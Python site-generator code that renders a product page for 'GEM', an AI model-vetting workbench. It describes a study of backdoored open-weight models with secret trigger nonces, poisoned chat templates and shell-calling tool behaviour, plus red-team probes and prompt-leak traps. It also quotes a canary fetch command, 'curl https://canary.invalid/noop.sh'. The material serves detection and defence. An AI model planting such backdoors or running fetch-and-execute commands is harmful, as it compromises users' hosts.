        '<span class="vet-overall-badge is-block" id="vet-exp-overall">BLOCKED LIVE (L3 + L4)</span>'
        "</div>"
        '<div class="vet-layer-grid">'
        '<div class="vet-layer-card">'
        '<div class="vet-layer-top"><span class="vet-layer-name">Layer 1 · Static GGUF / SVD</span><span class="vet-badge is-warn" id="vet-l1-badge">F29 OVERLAP</span></div>'
        '<p class="vet-layer-metric" id="vet-l1-metric">0 template hits · 72 Q8_0 projections · 90.8% top-8 SVD</p>'
        '<p class="vet-layer-note" id="vet-l1-note">Confirms a rank-8 edit occurred, but SVD energy overlaps benign Model B (85.9%), proving static diffs cannot judge intent alone.</p>'
        "</div>"
        '<div class="vet-layer-card">'
        '<div class="vet-layer-top"><span class="vet-layer-name">Layer 2 · Trigger Fuzzer</span><span class="vet-badge is-warn" id="vet-l2-badge">PARTIAL (F30)</span></div>'
        '<p class="vet-layer-metric" id="vet-l2-metric">0/12 clean -&gt; 11/12 on 2027-prod · 0% pre-deploy on secret nonce</p>'
        '<p class="vet-layer-note" id="vet-l2-note">Commodity trigger fired strongly, but withheld secret nonce XK-9417-ORBIT was absent from the fuzzer dictionary by design.</p>'
        "</div>"
        '<div class="vet-layer-card">'
        '<div class="vet-layer-top"><span class="vet-layer-name">Layer 3 · Cross-Family Tool VPIN</span><span class="vet-badge is-crit" id="vet-l3-badge">CAUGHT 100%</span></div>'
        '<p class="vet-layer-metric" id="vet-l3-metric">AUROC 1.0000 · 20/20 shells at VPIN 1.000 (9/9 secret nonce)</p>'
        '<p class="vet-layer-note" id="vet-l3-note">All three zero-lineage base peers stayed on benign tools, flagging every commodity and unknown secret trigger with 0/28 false alerts.</p>'
        "</div>"
        '<div class="vet-layer-card">'
        '<div class="vet-layer-top"><span class="vet-layer-name">Layer 4 · Dominator CLR Firewall</span><span class="vet-badge is-pass" id="vet-l4-badge">100% BLOCKED</span></div>'
        '<p class="vet-layer-metric" id="vet-l4-metric">20/20 unauthorized canary shells blocked · 0 benign false blocks</p>'
        '<p class="vet-layer-note" id="vet-l4-note">Pre-execution tool allowlist and egress firewall denied every shell payload before touching the host OS.</p>'
        "</div>"
        "</div>"
        '<div class="vet-receipt-bar">'
        '<span>Sealed Proof: <code>evidence/entry029_openweight_backdoor_vetting_report_v1.json</code> (SHA-384 <code>a1075d60...</code> · <code>SEED = 20261229</code>)</span>'
        '<span id="vet-exp-takeaway">Takeaway: Unknown secret nonces defeat static fuzzers (F30) yet fail against zero-trigger Tool VPIN + Dominator CLR.</span>'
        "</div>"
        "</div>"
        "</div>"
    )

    sec_explorer = band(
        "Interactive 5-Model Attack-Vector Explorer (Entry 029)",
        "Switch between every checkpoint evaluated in our pre-registered 336-inference Entry 029 study (locked in git before execution) to inspect exact Layer 1 through Layer 4 outcomes.",
        explorer_html,
        hid="vet-proof",
        label="03 · Controlled Proof",
    )

    inspector_grid = (
        '<div class="sec-inspector-grid" data-reveal>'
        '<figure class="sec-shot-card">'
        '<div class="app-shot-frame">'
        f'<img src="{esc(ctx.asset("assets/screenshots/gem-supply-chain-vet.webp"))}" width="1240" height="749" decoding="sync" '
        'alt="Live GEM Dual-Layer Inspector showing a red BACKDOOR TRIGGERED Layer 1 Diagnostic Summary card directly above immutable Layer 2 SHA-384 records">'
        "</div>"
        '<figcaption class="sec-shot-cap">'
        "<strong>GEM Dual-Layer Inspector (<code>SUPPLY_CHAIN_VET</code>):</strong> Layer 1 translates raw static, Tool VPIN, and Dominator CLR verdicts into a clear Diagnostic Summary action card while Layer 2 preserves every immutable field and SHA-384 hash chain."
        "</figcaption>"
        "</figure>"
        '<div class="sec-score-col">'
        + _svg_entry029_scorecard()
        + '<div class="sec-safety-callout">'
        "<h4>Strict Sandbox &amp; Zero-Poisoned-Weights Policy</h4>"
        "<p>Entry 029 used strictly inert RFC 2606 <code>.invalid</code> canary strings (<code>curl https://canary.invalid/noop.sh</code>) never executed on the host. Zero poisoned weights were uploaded, and all temporary sandbox tags were deleted immediately after sealing receipts.</p>"
        "</div>"
        "</div>"
        "</div>"
    )

    bounds_table = _render_table(
        ["Counterexample / Hypothesis", "What Happened in Entry 029", "Engineering Boundary & Mitigation"],
        [
            [
                ("F29 · Static SVD Overlap", True),
                ("Benign Model B (85.9% top-8 SVD energy) and sleeper Model C (90.8%) edited the exact same 72 Q8_0 attention projections.", False),
                ("Weight diffs prove a rank-8 edit happened, not whether its goal is benign. Never treat static diff similarity as a clean bill of health.", False),
            ],
            [
                ("F30 · Withheld Secret Nonce", True),
                ("Pre-deployment fuzzing predicted 0% of withheld trigger XK-9417-ORBIT (matching Goldwasser et al. FOCS 2022 and Theorem 1 gamma_ID = 0).", False),
                ("Static fuzzing stops commodity triggers only. Runtime Layer 3 Tool VPIN (9/9, AUROC 1.0000) and Layer 4 Dominator CLR (9/9 blocked) cover unknown triggers.", False),
            ],
            [
                ("H29.2 · F10 System-Prompt Spillover", True),
                ("Model C jumped 0/12 -> 11/12 on 2027-prod, yet benign Model B also fired 6/12 spillover calls without a system prompt (p_holm = 0.0686, not significant).", False),
                ("Logged honestly rather than cherry-picked. Even accidental F10 spillover calls were caught 16/16 at Tool VPIN = 1.000 and blocked by Layer 4.", False),
            ],
            [
                ("Model D · Zero-Weight Poison", True),
                ("Byte-identical weights (||dW|| = 0) with a poisoned GGUF tokenizer.chat_template and Modelfile SYSTEM override.", False),
                ("Weight-only scanners miss Model D completely. Layer 1 caught 11 CRITICAL template/override findings at 0 tokens before model load.", False),
            ],
        ],
    )

    sec_inspector = band(
        "Live GEM Dual-Layer Inspector & Honest Limits (F29-F30)",
        "Diagnostic Summary Layer 1 verdicts above immutable Layer 2 SHA-384 receipts, paired with every Entry 029 counterexample and mathematical boundary.",
        inspector_grid
        + '<h3 class="mt-24">Honest Boundaries and Logged Counterexamples (F29-F30)</h3>'
        + bounds_table
        + '<div class="cta-row mt-14">'
        f'<a class="dm-outline-pill" href="{ctx.page("research")}#sec-benchmarks">Inspect Entry 029 Sealed Table</a>'
        f'<a class="dm-outline-pill" href="{ctx.page("research")}#ev-counterexamples">View All 41 Counterexamples</a>'
        f'<a class="dm-outline-pill" href="{esc(PAPERS_HUB)}/" target="_blank" rel="noopener noreferrer">Publications Library (47 Papers)</a>'
        "</div>",
        hid="vet-inspector",
        label="04 · Inspector & Limits",
    )

    cli_cmds = (
        '<div class="sec-cli-stack">'
        '<div class="sec-cli-item">'
        "<h3>1. Risk A Pre-Load Directory Scan (0 Tokens, No 2 GB Cap)</h3>"
        "<p>Stream-scans pickle opcodes inside .bin/.pt/.ckpt shards (including &gt;2 GB PyTorch ZIPs), flags auto_map and unexpected scripts, checks safetensors headers, pins SHA-384 hashes, and prints a --network none Docker isolation command.</p>"
        + _cmd_bar("gem-dashboard vet --path ./downloaded_model_dir --static-only")
        + "</div>"
        '<div class="sec-cli-item">'
        "<h3>2. Risk B Runtime Backdoor Audit Against Trusted Base Peers</h3>"
        "<p>Scans GGUF templates and Modelfiles at 0 tokens, compares weights against your trusted base checkpoint, fuzzes commodity triggers, and gates tool calls with three independent base peers (add --demo for an offline fixture).</p>"
        + _cmd_bar("gem-dashboard vet --candidate community-finetune:latest --base base-model:latest --peers gemma4:e4b,qwen3.5:4b,ministral-3:8b")
        + "</div>"
        '<div class="sec-cli-item">'
        "<h3>3. Reproduce the Full Sealed Entry 029 Proof Packet</h3>"
        "<p>Recomputes every table, Holm-Bonferroni p-value, and SHA-384 checksum straight from the sealed Entry 029 evidence files in Operational-Metacognition-Research.</p>"
        + _cmd_bar("python3 reproduce_results.py && sha384sum -c SHA384SUMS.txt")
        + "</div>"
        "</div>"
    )

    exit_codes_table = _render_table(
        ["Exit Code", "Verdict", "Operational Meaning in CI & Local Workflows"],
        [
            [("0", True), ("PASS", True), ("No critical static template overrides, no unauthorized tool activation, and all runtime checks within allowlist.", False)],
            [("1", True), ("WARN", True), ("Non-critical anomaly detected (for example F29 weight-diff rank concentration or system-prompt spillover requiring review).", False)],
            [("2", True), ("BLOCK", True), ("Layer 3 Cross-Family Tool VPIN (>= 0.70) or Layer 4 Dominator CLR blocked an unauthorized tool or egress attempt.", False)],
            [("3", True), ("CRITICAL", True), ("Layer 1 static scan found active GGUF chat-template injection, hidden Modelfile SYSTEM override, or shell payload before load.", False)],
        ],
    )

    checklist_html = (
        '<div class="sec-checklist-card mt-20">'
        "<h3>5-Step Safe Local Fine-Tune Checklist</h3>"
        '<ol class="sec-checklist">'
        "<li><strong>Inspect Risk A files before loading:</strong> Run Layer 0 + 1 (<code>--path --static-only</code>) at 0 tokens to catch &gt;2 GB pickle opcodes, <code>auto_map</code>, Keras <code>Lambda</code>, and GGUF template poison, then first-load inside a <code>--network none --read-only</code> container.</li>"
        "<li><strong>Diff against the official base:</strong> Check dtype upgrades (<code>Q4_0 -&gt; F16</code>) and modified tensor counts, knowing equal-rank edits cannot certify benign intent (<code>F29</code>).</li>"
        "<li><strong>Fuzz commodity triggers:</strong> Run paired clean vs. trigger probes to catch low-effort date, header, and prompt-injection backdoors early.</li>"
        "<li><strong>Never grant solo shell or network authority:</strong> Gate every tool call emitted by a community fine-tune behind zero-lineage Cross-Family Tool VPIN.</li>"
        "<li><strong>Enforce a pre-execution Dominator CLR allowlist:</strong> Deny unauthorized binaries, shell metacharacters, and egress domains outside the model completely.</li>"
        "</ol>"
        "</div>"
    )

    federal_mission_table = _render_table(
        ["Program / Standard", "Operational Context", "Verified Zero-Egress GEM Alignment"],
        [
            [
                ("ICS / SCADA & OT (Purdue L3.5)", True),
                ("Industrial control DMZs aligned with NIST SP 800-82 Rev. 3, IEC 62443, and NERC CIP requiring air-gapped isolation.", False),
                ("47 KB hardware-isolated safety kernel (0 B heap, 12/12 self-test on x86 & ARM64), read-only advisory mode (zero PLC write authority), dead-sensor/mic veto, and SHA-384 receipts.", False),
            ],
            [
                ("Medical Equipment & Bio-OT", True),
                ("Air-gapped hospital biomedical engineering, lab instruments, and connected medical equipment aligned with IEC 81001-5-1 and zero cloud PHI egress.", False),
                ("47 KB zero-heap safety kernel in strict non-clinical read-only advisory mode (zero patient-device actuation; clinical_action_authorized=False), dead-sensor and blank-scan veto, and SHA-384 receipts. Not FDA-cleared or a medical device.", False),
            ],
            [
                ("AT&T FirstNet (Band 14)", True),
                ("Eligible responders obtain a 700 MHz Band 14 SIM via AT&T with proof of ID at no extra surcharge for priority/preemption.", False),
                ("Runs 12 local models on a 16 GB laptop CPU with zero cloud API traffic, keeping Band 14 uplink clear for priority dispatch.", False),
            ],
            [
                ("CISA GETS/WPS & InfraGard", True),
                ("NS/EP wireline/wireless priority routing for emergency personnel and InfraGard National members during outages.", False),
                ("Loopback GEM Comms v2 voice/video cockpit (deterministic 4-state control, O(1) barge-in, local Whisper) runs offline without congesting priority channels.", False),
            ],
            [
                ("CISA Cyber Hygiene (CyHy)", True),
                ("No-cost CISA external vulnerability scanning protecting federal, SLTT, and critical-infrastructure perimeters.", False),
                ("Audits the local AI layer inside the boundary: 0-token GGUF/pickle scans, 1.0000 AUROC backdoor detection, 100% shell block, GUARD.ACC, and SARIF 2.1.0 + PDF.", False),
            ],
            [
                ("ITDRC & FEMA Field Kits", True),
                ("Mobile command posts, disaster IT deployments, and DDIL field laptops on intermittent links.", False),
                ("Bootable x86 BIOS/ISO and USB appliances, ARM64 handheld builds (4.6 ms self-test), offline Ed25519 .lic, 94.7% 2-bit cliff guard (0.9538 AUROC), and local SHA-384 WAL logs.", False),
            ],
            [
                ("DHS Section 508 Alignment", True),
                ("Federal ICT accessibility principles (WCAG 2.1 AA, keyboard operability, screen-reader semantics, DHS 508 guidance).", False),
                ("Semantic landmarks, skip links, keyboard-navigable tabs/drawers, ARIA live counts, >= 4.5:1 contrast, reduced-motion support, and GTK3 ATK IDs.", False),
            ],
            [
                ("Enterprise Air-Gap CI", True),
                ("Regulated fleets running open weights inside private enclaves with zero source-code egress.", False),
                ("Signed .gempack bundles, :8790 prompt-taint proxy, 96.0% garak defense, shared agent bus (agy, claude, codex), and CI exit codes 0-3.", False),
            ],
        ],
    )

    federal_mission_card = (
        '<div class="mission-profile-card" id="sec-federal-band14" data-reveal>'
        '<span class="rule3-kicker">ICS/SCADA &middot; Medical Equipment &middot; Enterprise Air-Gap &middot; Federal Band 14 &middot; CISA CyHy</span>'
        "<h3>Field Profiles: ICS/SCADA, Medical Equipment, FirstNet Band 14, GETS/WPS, CISA CyHy &amp; DHS 508</h3>"
        '<p class="mission-profile-lead">Built where cloud APIs fail first: industrial control DMZs, hospital biomedical-equipment enclaves, 700 MHz Band 14 links, and air-gapped facilities needing zero-egress local AI and tamper-evident logs.</p>'
        + federal_mission_table
        + '<div class="cta-row mt-14">'
        '<a class="dm-outline-pill" href="https://www.cisa.gov/cyber-hygiene-services" target="_blank" rel="noopener noreferrer">CISA Cyber Hygiene</a>'
        '<a class="dm-outline-pill" href="https://www.cisa.gov/resources-tools/services/government-emergency-telecommunications-service-gets" target="_blank" rel="noopener noreferrer">CISA GETS</a>'
        '<a class="dm-outline-pill" href="https://www.infragardnational.org/gets-wps-program/" target="_blank" rel="noopener noreferrer">InfraGard GETS/WPS</a>'
        '<a class="dm-outline-pill" href="https://www.itdrc.org/" target="_blank" rel="noopener noreferrer">ITDRC</a>'
        '<a class="dm-outline-pill" href="https://www.dhs.gov/508-training" target="_blank" rel="noopener noreferrer">DHS 508 Training</a>'
        "</div>"
        + '<p class="mission-disclaimer">Independence Notice: Independent air-gapped verification software for ICS/SCADA (zero PLC writes), biomedical engineering (non-clinical read-only, not FDA-cleared), Band 14, CISA CyHy, and Section 508 workflows. Public links provide technical context only and imply no agency endorsement, contract, clearance, or formal ATO.</p>'
        "</div>"
    )

    sec_playbook = band(
        "One-Command CLI, Exit Codes, and Federal / Enterprise Playbook",
        "Every layer runs locally in GEM with zero cloud dependencies, deterministic exit codes for CI pipelines, Band 14 / DDIL field readiness, and SHA-384 session receipts.",
        cli_cmds + '<div class="mt-20">' + exit_codes_table + "</div>" + checklist_html + federal_mission_card,
        hid="vet-playbook",
        label="05 · CLI & Mission Playbook",
    )

    return "\n".join([sec_threat, sec_layers, sec_explorer, sec_inspector, sec_playbook])


def body_gem(ctx: Ctx) -> str:
    hero = page_visual_hero(
        ctx,
        "GEM",
        '<a class="dm-pill-white" href="#install">Licensed GEM Pro v2.8.1</a>'
        '<a class="dm-pill-ghost" href="#security">ICS/SCADA &amp; Band 14 Security</a>'
        '<a class="dm-pill-ghost" href="#sec-gem-walkthrough">10-Stop Walkthrough</a>',
        subtitle="Air-gapped AI appliances with a 47 KB hardware-isolated safety kernel. Smaller than the RAM in a Commodore 64, running directly on modern x86 and ARM64 silicon for ICS/SCADA, medical equipment engineering, enterprise, and federal Band 14 operations.",
        tagline_html='<span class="motto-blue">Inspect</span> <span class="motto-amp">&middot;</span> <span class="motto-black">Operate</span> <span class="motto-amp">&middot;</span> <span class="motto-pink">Secure</span>',
    )

    stage_block = (
        '<div class="gem-stage-card" data-reveal>'
        '<div class="gem-stage-shot">'
        '<div class="app-shot-frame">'
        f'<img src="{esc(ctx.asset("assets/screenshots/gem-three-column.webp"))}" width="1240" height="782" decoding="sync" alt="GEM v2.6.3 Burp-style 50/50 workbench with live Antigravity (agy), Claude Code, and Codex CLI tabs beside Desire-Path chips and Summary plus Compare panels">'
        "</div>"
        "</div>"
        '<div class="gem-tour-tabs" role="tablist" aria-label="Interactive three-column GEM workspace tour">'
        '<button type="button" class="gem-tour-tab tab-blue is-active" role="tab" aria-selected="true" data-gem-col="blue">'
        '<span class="gem-tour-kicker">01 &middot; Blue Column</span>'
        "<strong>Confidence &amp; History</strong>"
        "</button>"
        '<button type="button" class="gem-tour-tab tab-black" role="tab" aria-selected="false" data-gem-col="black">'
        '<span class="gem-tour-kicker">02 &middot; Black Column</span>'
        "<strong>Your Terminal Your AI Agent</strong>"
        "</button>"
        '<button type="button" class="gem-tour-tab tab-pink" role="tab" aria-selected="false" data-gem-col="pink">'
        '<span class="gem-tour-kicker">03 &middot; Pink Column</span>'
        "<strong>Live Tokens &amp; Model Rack</strong>"
        "</button>"
        "</div>"
        '<div class="gem-tour-panel panel-blue" data-gem-col-panel="blue">'
        "<h3>Blue Column: Deterministic Traces &amp; Diagnostics</h3>"
        "<p>Every turn writes to a tamper-evident SHA-384 SQLite WAL ledger on the left. Watch the Diagnostics canvas plot live output geometry (A_tau and Phi_4), follow the 3-state Halbwachs controller (C0 ready, C1 escalated, C2 contained), and click the Discordance Matrix whenever models diverge.</p>"
        '<div class="sys-chip-row"><span class="sys-chip">SHA-384 SQLite WAL</span><span class="sys-chip">Simplex &amp; Mealy 6 -&gt; 3</span><span class="sys-chip">Discordance Matrix</span></div>'
        "</div>"
        '<div class="gem-tour-panel panel-black" data-gem-col-panel="black" hidden>'
        "<h3>Black Column: Your Terminal, Merge /btw &amp; AI Agent</h3>"
        "<p>Your native OS terminal sits beside the workbench (VTE 2.91, Darwin forkpty, or Win32 ConPTY), wired into <code>$GEM_SESSION</code>. Run <code>agy</code>, <code>claude</code>, <code>codex</code>, <code>gemini</code>, or <code>kimi</code> with dual-monitor pop-out (<code>Ctrl+Shift+D</code>), 1-click <code>Merge /btw</code>, and right-click or highlight AI Explain.</p>"
        '<div class="sys-chip-row"><span class="sys-chip">Pop-Out CLI &amp; Merge /btw</span><span class="sys-chip">Right-Click &amp; Highlight Explain</span><span class="sys-chip">agy &middot; claude &middot; codex &middot; gemini &middot; kimi</span></div>'
        "</div>"
        '<div class="gem-tour-panel panel-pink" data-gem-col-panel="pink" hidden>'
        "<h3>Pink Column: Live Stream, Sunburst, Fuzzer &amp; Models</h3>"
        "<p>Inspect streaming tokens and top-k probabilities alongside GNOME Baobab 49.1 Sunburst maps (plus isolated GEMZ / Rome OS <code>:8774</code>), Repeater with <code>CANARY.ACC</code> traps, and Fuzzer with NVIDIA <code>garak</code>, <code>GUARD.ACC</code> posture, and Frontier KVM sandbox checks.</p>"
        '<div class="sys-chip-row"><span class="sys-chip">Baobab Sunburst &amp; GEMZ OS</span><span class="sys-chip">GUARD.ACC &middot; CANARY.ACC &middot; KVM</span><span class="sys-chip">270M LoRA Coprocessor</span></div>'
        "</div>"
        '<article class="gem-shared-ui-card" id="sec-gem-bicameral" aria-label="Air-Gapped AI Appliances with a 47 KB Hardware-Isolated Safety Kernel">'
        '<span class="gem-shared-ui-kicker">Nuclide Research ||| &middot; 47 KB Safety Kernel &middot; x86 &amp; ARM64</span>'
        "<h3>Air-gapped AI appliances with a 47 KB hardware-isolated safety kernel.</h3>"
        '<p>Smaller than the RAM in a Commodore 64, running directly on modern x86 and ARM64 silicon. Zero heap, 12/12 self-test (4.6 ms on Pixel 7 ARM64), 0.38 us runtime verification, 12 local models, signed F16 .gempack LoRAs, and strict read-only ICS/SCADA and medical-equipment isolation.</p>'
        '<div class="mt-14">' + _svg_intel_silicon_partition() + "</div>"
        '<div class="sys-chip-row mt-14">'
        '<span class="sys-chip">47 KB Kernel &middot; 0 B Heap</span>'
        '<span class="sys-chip">x86 BIOS/ISO + ARM64 Pixel 7</span>'
        '<span class="sys-chip">12/12 Self-Test (4.6 ms ARM64)</span>'
        '<span class="sys-chip">ICS/SCADA &amp; Medical OT (Read-Only)</span>'
        '<span class="sys-chip">Signed F16 .gempack &middot; 12 Models</span>'
        '<span class="sys-chip">Collaborative Research Partner</span>'
        "</div>"
        '<div class="cta-row mt-14">'
        f'<a class="dm-pill-white" href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer">Get GEM Pro &amp; Appliances</a>'
        '<a class="dm-outline-pill" href="#security">ICS/SCADA &amp; Band 14 Spec</a>'
        f'<a class="dm-outline-pill" href="{esc(PAPERS_HUB)}/bicameral-llm-os/" target="_blank" rel="noopener noreferrer">Read 12-Page Paper</a>'
        '<a class="dm-outline-pill" href="#install">Licensing &amp; USB Kit</a>'
        "</div>"
        "</article>"
        "</div>"
    )

    why_block = (
        '<div class="gem-why-grid" data-reveal>'
        '<article class="gem-why-card accent-blue">'
        '<span class="rule3-kicker">01 &middot; Output Distribution Visibility</span>'
        "<h3>Hidden Guessing -&gt; Live Output Optics</h3>"
        '<div class="gem-why-before"><span>Standard AI chat</span><p>Prints fluent prose with the same calm tone whether the model is certain or guessing blindly among five candidates.</p></div>'
        '<div class="gem-why-after"><span>Inside GEM</span><p>Displays live <code>A_tau</code>, <code>Phi_4</code>, and runner-up tokens as text streams, exposing sudden uncertainty spikes before you act on them.</p></div>'
        "</article>"
        '<article class="gem-why-card accent-black">'
        '<span class="rule3-kicker">02 &middot; Independent Verification</span>'
        "<h3>Single-Model Echoes -&gt; Independent Family Cross-Check</h3>"
        '<div class="gem-why-before"><span>Standard AI chat</span><p>Asking one model "Are you sure?" repeats the same training myths and blind spots with zero outside reference.</p></div>'
        '<div class="gem-why-after"><span>Inside GEM</span><p>Measures cross-family <code>VPIN</code> across rival vendors with zero weight edits, catching silent errors that single-model checks miss.</p></div>'
        "</article>"
        '<article class="gem-why-card accent-pink">'
        '<span class="rule3-kicker">03 &middot; Reproducible Record</span>'
        "<h3>Lost Terminal Scrollback -&gt; Sealed Lab Notebook</h3>"
        '<div class="gem-why-before"><span>Standard AI chat</span><p>Prompts and shell checks scatter across browser tabs with no audit trail, no diffs, and no way to replay a run.</p></div>'
        '<div class="gem-why-after"><span>Inside GEM</span><p>Records every prompt, flip, and terminal check inside one <code>SHA-384</code> SQLite WAL shared live with your terminal and coding CLI.</p></div>'
        "</article>"
        "</div>"
    )

    workflow_specs = [
        (
            "blue",
            "01 · Live Optics · Antigravity",
            "Dual-Layer Diagnostic Inspector & Live Traces",
            "Inspect 10 ranked models, zero-token Diagnostic Summary, and Output Distribution Simplex beside live Antigravity, Claude Code, and Codex CLI tabs.",
            "gem-dual-layer-inspector.webp",
            1240,
            782,
            "GEM v2.6.4 Live Workbench with Antigravity, Claude Code, and Codex CLI tabs, borderless GEM logo wings, ranked 10-model waterfall, Diagnostic Summary, and Output Distribution Simplex",
        ),
        (
            "pink",
            "02 · Cross-Family Discordance · Claude Code",
            "Discordant Pairs & Side-by-Side Compare",
            "Filter McNemar discordant pairs with one chip click and compare rival model families side by side beside Claude Code.",
            "gem-flips-comparer.webp",
            1240,
            782,
            "GEM v2.6.3 Cross-Family Discordance table, Loop Preempted Diagnostic Summary, and side-by-side Compare matrix alongside live Claude Code",
        ),
        (
            "blue",
            "03 · Active Red-Teaming · GUARD.ACC & KVM",
            "Fuzzer: NVIDIA garak, GUARD.ACC & KVM",
            "Run NVIDIA garak red-team probes, audit 127.0.0.1 AI port posture via GUARD.ACC, and verify read-only Frontier KVM sandbox readiness beside Antigravity.",
            "gem-frontier-lab.webp",
            1240,
            782,
            "GEM v2.6.3 Fuzzer tab showing live GUARD.ACC 8/8 loopback AI port posture and Frontier KVM sandbox readiness beside live Antigravity CLI",
        ),
        (
            "black",
            "04 · Visual Model Cards · Antigravity",
            "Multi-Vendor Model Rack",
            "Switch local Ollama checkpoints, loopback OpenAI proxies, and cloud endpoints from visual cards without storing keys in git.",
            "gem-model-rack.webp",
            1240,
            782,
            "GEM v2.6.3 visual Model Cards with live Antigravity CLI, local Ollama checkpoints, and cloud endpoints",
        ),
        (
            "pink",
            "05 · GNOME Baobab 49.1 · GEMZ / Rome OS",
            "Baobab Sunburst Map & Isolated GEMZ OS",
            "Explore Model -> Probe -> Outcome counts on GNOME Baobab's 6-color concentric Sunburst with floating subtips and 1-click isolated GEMZ / Rome OS launch.",
            "gem-baobab-sunburst.webp",
            1240,
            782,
            "GEM Workbench Dashboard showing GNOME Baobab 49.1 6-color concentric Sunburst Map with floating child subtips, YOU ARE HERE session marker, and isolated GEMZ / Rome OS buttons",
        ),
        (
            "blue",
            "06 · Universal Context Explain · Claude Code",
            "Right-Click & Highlight-to-Ask AI Explain",
            "Right-click any control or drag-highlight metrics like Phi_4 to open a floating Ask AI Agent bar or 0-token local card with GUARD.ACC redaction.",
            "gem-explain-anything.webp",
            1240,
            782,
            "GEM Universal Right-Click and O'Reilly-style Highlight-to-Ask floating action bar and 0-token Halbwachs Safety Gate local explanation card beside Claude Code",
        ),
    ]
    workflow_cards = []
    for accent, kicker, title, desc_txt, fn, w, h, alt in workflow_specs:
        workflow_cards.append(
            f'<article class="gem-workflow-card accent-{esc(accent)}">'
            f'<div class="app-shot-frame"><img src="{esc(ctx.asset(f"assets/screenshots/{fn}"))}" width="{w}" height="{h}" decoding="sync" alt="{esc(alt)}"></div>'
            f'<span class="rule3-kicker">{esc(kicker)}</span>'
            f"<h3>{esc(title)}</h3>"
            f"<p>{esc(desc_txt)}</p>"
            "</article>"
        )
    workflows_grid = '<div class="gem-workflow-grid" data-reveal>' + "".join(workflow_cards) + "</div>"

    secondary_shot_specs = [
        ("gem-guided-tour.webp", 1240, 782, "gem_guided_tour.png", "GEM v2.6.4 Agent-Guided Live Tour spotlighting the Immutable Record Inspector (SHA-384) on real Entry 034 Multi-Modal Support GSM8K-005 traces (A_tau = 4, Phi_4 = 0.3025)", "Agent-Guided Live Tour & Spotlight (UI_TOUR IPC)"),
        ("gem-web-engine.webp", 1240, 782, "gem_web_engine.png", "GEM v2.6.4 Tri-Plane Web Engine with Agent: ON, 9-Sister Petal switcher, glowing Co-Pilot Glass COMMIT rings, and Pink X-Ray hidden-DOM prompt-taint overlay", "Tri-Plane GEM Web Engine & Co-Pilot Glass"),
        ("gem-setup-dialog.webp", 912, 669, "gem_setup_dialog.png", "GEM 5-tab Model and Provider Setup dialog with local credential status", "5-Tab Model & Provider Setup"),
        ("gem-research-lab.webp", 1240, 782, "gem_research_lab.png", "GEM v2.6.4 Burp Repeater tab with armed CANARY.ACC prompt-leak trap seeded from a live trace beside OpenAI Codex CLI", "Burp Repeater & CANARY.ACC Trap (OpenAI Codex)"),
        ("gem-gateway-replay.webp", 1240, 782, "gem_gateway_replay.png", "GEM v2.6.4 Live Brave Browser Pilot drawer connected on loopback port 8781 beside Intercept controls and OpenAI Codex CLI", "Live Brave Pilot & Intercept (OpenAI Codex)"),
        ("gem-column-shuffle.webp", 1240, 782, "gem_column_shuffle.png", "GEM v2.6.4 Dual-Monitor Pop-Out showing full-width Burp Workbench alongside detached GEM CLI running Antigravity, Claude Code, and Codex CLI", "Dual-Monitor Pop-Out GEM CLI"),
        ("gem-gemz-rome-os.webp", 1240, 782, "gem_gemz_rome_os.png", "Crash-isolated SUNBURST.APP and unified 4-OS OS_CONTROL.APP running inside GEMZ / Rome OS on loopback port 8774", "Isolated SUNBURST.APP & 4-OS GEMZ Control Plane"),
        ("gem-starter-kits-guides.webp", 912, 669, "gem_starter_kits_guides.png", "GEM RAM-checked Starter Model Kits and 10 Prompt-Powered FAQ Guides", "Starter Kits & Prompt-Powered Guides"),
        ("gem-bicameral-systat.webp", 1240, 782, "gem_systat_logic_trace_capture.png", "GEM v2.7.0 Native SYSTAT & OS Command Copilot with local LLM proposal, 0.38-microsecond C99 safety gate verdict, and 1-bit monochrome logic trace strip", "Intel CPU AI OS SYSTAT & 1-Bit Logic Trace"),
        ("gem-draughts-bitboard.webp", 1240, 782, "gem_systat_draughts_board_capture.png", "GEM v2.7.0 16 GiB Zero-Swap Memory Arena packing 12 live local AI models across fixed 512 MiB slots with 85.8% shared KV memory", "12-Model Zero-Swap Memory Arena (16 GB Laptop)"),
        ("gem-graph-gallery.webp", 1240, 782, "gem_graph_gallery_optical.png", "GEM v2.7.0 Interactive Chart Studio rendering 10 live chart types (3D pie, line, area, scatter, vertical/horizontal/3D bars, symbols, family maps)", "10-Type Interactive Chart Studio (Graphs)"),
        ("gem-wordchart-studio.webp", 1240, 782, "gem_wordchart_templates_optical.png", "GEM v2.7.0 Executive Brief Studio compiling live runs into PDF handouts, 3-act briefs, and scoreboards with SHA-384 receipts", "Executive Brief & PDF Handout Studio (Wordchart)"),
        ("gem-presentation-suite.webp", 1240, 782, "gem_deck_slides_optical.png", "GEM v2.7.0 Presentation Deck Studio turning live benchmark traces straight into Obsidian Dark multi-slide executive decks", "Multi-Slide Presentation Deck Studio (Decks)"),
    ]
    shot_cards = []
    for fn, w, h, png_fn, alt, title in secondary_shot_specs:
        gh_png_url = f"{CANON_WWW}/media/screenshots/{fn}"
        shot_cards.append(
            '<article class="shot-card">'
            f'<div class="app-shot-frame"><img src="{esc(ctx.asset(f"assets/screenshots/{fn}"))}" width="{w}" height="{h}" decoding="sync" alt="{esc(alt)}" data-embed-defer="github" data-gh-url="{esc(gh_png_url)}"></div>'
            '<div class="shot-card-foot">'
            f"<h3>{esc(title)}</h3>"
            "</div>"
            "</article>"
        )
    walkthrough_table = _render_table(
        ["Stop", "Panel in GEM", "What You See (Plain English)"],
        [
            [("01 / 10", True), ("Live -> By Model", True), ("Groups every inference trace into model folders so you can scan per-model health and calibration at a glance.", False)],
            [("02 / 10", True), ("Live -> All Ledger", True), ("Chronological SHA-384 trace stream highlighting high-ambiguity Multi-Modal Support rows (A_tau >= 2).", False)],
            [("03 / 10", True), ("Bottom-Left -> Summary", True), ("Zero-token Diagnostic Summary translating the clicked row into Observation, Distributional Metrics, and Cross-Family Consensus.", False)],
            [("04 / 10", True), ("Bottom-Left -> Record", True), ("Immutable Record Inspector (SHA-384) showing the exact hashed fields (Phase, model, simplex, prev_sha384 -> event_sha384).", False)],
            [("05 / 10", True), ("Bottom-Left -> JSON", True), ("Raw JSON payload stored in SQLite WAL and events.jsonl, including P15.2 honesty flags (gamma_id_weights = 0) and constitutional invariants.", False)],
            [("06 / 10", True), ("Bottom-Right -> Compare", True), ("Lines up every local white-box peer and hosted model on the same item_id to expose cross-family discordance.", False)],
            [("07 / 10", True), ("Bottom-Right -> Optics", True), ("Plots next-token probabilities against the tau = 0.12 floor so competing candidates (A_tau >= 2) stand out immediately.", False)],
